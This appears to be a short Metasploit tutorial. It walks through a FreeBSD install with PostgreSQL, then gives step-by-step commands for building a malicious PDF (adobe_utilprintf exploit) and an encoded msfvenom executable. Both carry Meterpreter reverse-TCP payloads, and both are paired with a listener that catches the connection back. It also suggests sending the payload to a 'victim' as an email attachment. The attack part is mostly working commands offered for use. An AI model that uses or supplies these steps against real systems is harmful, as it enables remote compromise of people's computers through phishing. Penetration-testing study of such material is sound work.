## Resources

https://www.offensive-security.com/metasploit-unleashed/client-side-exploits/



### Configuration

`pkg install metasploit`

Install PostgreSQL

`pkg install postgresql95-server`

Set postgresql to automatically start, initialize the database, and start the service

`sysrc postgresql_enable=yes`

`mkdir /usr/local/pgsql/data`

`chown pgsql /usr/local/pgsql/data`

`service postgresql initdb`

`service postgresql start`

Create the postgresql "msf_user" user and "msf_database" database

`createuser msf_user -U pgsql -P`

`createdb msf_database -U pgsql`

Launch the Metasploit Framework Console and connect the database

`msfconsole`

`db_connect msf_user@localhost:5432/msf_database`

Verify the connection

`db_status`

## Usage

Most activity involves creating a payload via msfvenom and then establishing a listener via metasploit for the "victim" device to connect back to when they execute the payload (which includes the host/port to be used).

### Windows "victim" example

Launch the Metasploit Framework Console

`msfconsole`

Generate a payload with the LHOST and LPORT variables specifying the IP and port our host will be listening on. The host IP can be a private or public IP address, just keep in mind that if it's public, firewall rules and address translation will need to be accounted for. Replace the IP address and port appropriately.

`use exploit/windows/fileformat/adobe_utilprintf`

`set FILENAME Bad_PDF.pdf`

`set PAYLOAD windows/meterpreter/reverse_tcp`

`set LHOST 10.1.1.10`

`set LPORT 4444`

Verify the options we've set

`show options`

Generate the actual payload/file

`exploit`

Now, we set up the multi handler listener. We will use the same LHOST and LPORT parameters to match our payload.

`use exploit/multi/handler`

`set PAYLOAD windows/meterpreter/reverse_tcp`

`set LHOST 10.1.1.10`

`set LPORT 4444`

`exploit`

Now that our payload has been created and our listener is active, we need to deliver the payload and (hope) it gets executed. One method is to send an email with the payload as an attachment. There are many ways to get this done.

### Another Windows example

This time we'll use msfvenom to generate our Windows payload using the same host/port as in our previous example. The "-f" flag allows us to specify the format (exe), the "-e" flag lets us specify the specific encoder, and the "-o" flag lets us specify the output to generate (a file called payload.exe)

`msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.1.1.10 LPORT=4444 -f exe -e x86/shikata_ga_nai -o payload.exe`